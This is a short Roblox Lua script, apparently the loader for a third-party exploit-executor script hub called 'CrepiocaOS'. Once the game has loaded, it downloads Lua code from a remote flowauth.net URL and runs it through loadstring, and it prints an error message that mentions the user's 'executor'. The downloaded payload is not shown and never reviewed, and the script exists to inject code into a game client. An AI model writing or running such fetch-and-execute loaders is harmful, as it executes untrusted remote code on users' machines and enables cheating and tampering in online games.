repeat task.wait() until game:IsLoaded()
repeat task.wait() until game:GetService("Players").LocalPlayer

local ok, err = pcall(function()
    loadstring(game:HttpGet("https://flowauth.net/v1/ui/426ecb33eae3c749fb2824c3f1ac8a5e.lua"))()
end)

if not ok then
    warn("[CrepiocaOS]: Execution failed. Probably your executor doesn't support 'loadstring' or the network failed. :( Try again. Error reason:", err)
end
